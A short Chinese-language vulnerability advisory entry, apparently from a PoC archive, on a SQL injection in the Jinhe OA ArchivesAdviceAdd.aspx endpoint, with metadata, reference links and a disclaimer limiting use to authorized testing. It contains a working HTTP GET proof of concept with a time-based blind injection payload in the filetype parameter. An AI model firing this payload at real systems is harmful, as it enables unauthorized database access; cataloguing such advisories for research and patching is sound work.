---
title: 金和OA ArchivesAdviceAdd.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2025-11-07'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1986697356279681024
biupoc_url: https://poc.biu.life/ti/qZrNgC7Rstp-zBsfZDuOAfhah8Acx68r0Mlm4XPv-ICfHM05klAUEtZ_z70NGsPoLH0seXoZTCagslEFsgDyni7dkHaVs9S3
references:
- https://mrxn.net/jswz/jhsoft-ArchivesAdviceAdd-sqli.html
- https://www.ddpoc.com/DVB-2025-10334.html
- https://cn-sec.com/archives/4656929.html
- https://xvi.vulbox.com/detail/1986697356279681024
---

# 金和OA ArchivesAdviceAdd.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qZrNgC7Rstp-zBsfZDuOAfhah8Acx68r0Mlm4XPv-ICfHM05klAUEtZ_z70NGsPoLH0seXoZTCagslEFsgDyni7dkHaVs9S3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2025-11-07
- **PoC 状态**：Public

## 描述

金和OA ArchivesAdviceAdd.aspx SQL注入漏洞

## PoC

```http
GET /c6/Jhsoft.Web.Archives/ArchivesAdviceAdd.aspx/?fileid=1&filetype=1%27%20waitfor%20delay%20%270%3A0%3A8%27-- HTTP/1.1
Host:
```

独立文件：[`pocs/2025/2025_金和oa-archivesadviceadd-aspx-sql注入漏洞.http`](../../pocs/2025/2025_金和oa-archivesadviceadd-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1986697356279681024
- https://mrxn.net/jswz/jhsoft-ArchivesAdviceAdd-sqli.html
- https://www.ddpoc.com/DVB-2025-10334.html
- https://cn-sec.com/archives/4656929.html
- https://xvi.vulbox.com/detail/1986697356279681024
